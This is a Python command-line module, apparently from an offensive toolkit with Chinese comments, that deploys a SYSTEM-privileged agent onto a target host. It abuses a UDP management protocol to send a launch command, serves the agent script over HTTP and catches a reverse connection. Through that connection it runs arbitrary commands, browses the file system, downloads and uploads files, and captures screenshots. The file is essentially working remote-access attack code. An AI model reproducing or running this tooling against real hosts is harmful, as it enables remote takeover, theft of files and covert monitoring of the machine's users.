# -*- coding: utf-8 -*-
"""CLI Agent 子命令：投放 SYSTEM Agent 并执行一次性命令（脚本 HttpServer + 反连）。"""
from __future__ import annotations

import os

from oseasy_toolkit.app.cli.shared import _log, _write_bytes


def cmd_agent(args):
    """投放 SYSTEM Agent 并执行一次性命令（CLI 与 GUI 共用 features/agent/）。"""
    from oseasy_toolkit.core.protocol import local_ip
    from oseasy_toolkit.features import agent as A
    from oseasy_toolkit.features.udp import mmpc9030 as S

    if not args.yes:
        _log("投放 Agent 属高风险动作：确认目标已获授权后加 --yes 再执行", "err")
        return 2
    host = (args.host or "").strip()
    if not host:
        _log("缺少 --host", "err")
        return 2
    ip = args.local_ip or local_ip()
    auto = not args.no_auto_port
    sess = A.AgentSession(bind=args.bind,
                          http_port=0 if auto else args.http_port,
                          rev_port=0 if auto else args.rev_port,
                          accept_timeout=args.wait, on_log=_log,
                          mode=args.mode, interp=args.interp,
                          py_exe=getattr(args, "py_exe", ""),
                          ps_fallback=getattr(args, "ps_fallback", False))
    try:
        ports = sess.start(ip)
        _log("本机 %s；端口 脚本 %d / 反连 %d；模式 %s"
             % (ip, ports["http"], ports["rev"], args.mode))
        cmd3 = sess.cmd3(ip)
        _log("启动命令: %s" % cmd3)
        res = S.deploy_agent_cmd3(host, cmd3)
        _log("killallproc → %s sent=%s err=%s"
             % (host, res.get("sent"), res.get("error")))
        if not res.get("sent"):
            return 1
        _log("等待 Agent 反连 %s:%d（最多 %ss）…" % (ip, ports["rev"], args.wait))
        if not sess.wait(args.wait):
            _log("等待失败: %s" % (sess.error or "未知原因"), "err")
            return 1
        agent = sess.agent
        _log("已连接: %s" % (agent.greeting or ""))
        if args.info or not any([args.exec_cmd, args.ls, args.get, args.put, args.shot]):
            _log("identity: %s" % " | ".join(agent.info()))
        for cmd in (args.exec_cmd or []):
            _log("$ %s" % cmd)
            print(agent.exec_cmd(cmd).rstrip())
        if args.ls:
            for entry in agent.ls(args.ls):
                _log("  %-40s %10s  %s"
                     % (entry["name"],
                        "-" if entry["dir"] else S.natural_size(entry["size"]),
                        S.ticks_to_str(entry["ticks"])))
        if args.get:
            remote, local = args.get
            local = local or os.path.basename(remote.replace("\\", "/"))
            n = agent.download(remote, local)
            _log("下载 %s → %s (%s)" % (remote, local, S.natural_size(n)))
        if args.put:
            local, remote = args.put
            remote = remote or os.path.basename(local)
            n = agent.put_file(local, remote)
            _log("上传 %s → %s (%s)" % (local, remote, S.natural_size(n)))
        if args.shot:
            data = agent.shot()
            _write_bytes(args.shot, data)
            _log("截图 %s (%s)" % (args.shot, S.natural_size(len(data))))
        return 0
    finally:
        sess.stop()
